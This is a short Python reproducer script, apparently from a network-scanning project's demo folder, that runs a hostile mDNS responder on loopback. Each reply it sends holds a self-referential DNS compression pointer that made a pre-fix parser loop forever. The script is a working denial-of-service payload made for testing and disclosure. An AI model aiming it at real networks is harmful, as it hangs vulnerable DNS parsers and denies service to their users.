#!/usr/bin/env python3
"""A hostile mDNS responder — the reproducer for finding ⑳.

Answers every query with a DNS name whose compression pointer points at its own
offset. Before the fix in internal/scan/names.go, readName followed that pointer
forever: the sweep never finished, produced no output, and burned 100% of a core.
The socket deadline does not help, because it has already expired by the time
parsing begins.

Nothing here is privileged and nothing is scanned — it binds one UDP port on
loopback and waits.

    # terminal 1
    docs/demo/evilmdns.py 5353

    # terminal 2 — should return in well under a second
    time ./narc subnet 127.0.0.1/32 --json

A pre-fix binary hangs until you kill it. See analysis.md §2.5.
"""

import socket
import sys

port = int(sys.argv[1]) if len(sys.argv) > 1 else 5353

# 12-byte DNS header claiming one answer, then a name at offset 12 that is a
# compression pointer (0xC0) to offset 12 — itself.
reply = bytearray(32)
reply[2] = 0x84  # flags: response, authoritative
reply[6] = 0x00  # ancount high
reply[7] = 0x01  # ancount low
reply[12] = 0xC0
reply[13] = 0x0C

s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", port))
print(f"evil mDNS responder on 127.0.0.1:{port} (ctrl-c to stop)", flush=True)

while True:
    try:
        data, addr = s.recvfrom(2048)
    except KeyboardInterrupt:
        break
    except OSError:
        break
    print(f"  query from {addr}, {len(data)} bytes -> self-referential pointer", flush=True)
    s.sendto(bytes(reply), addr)
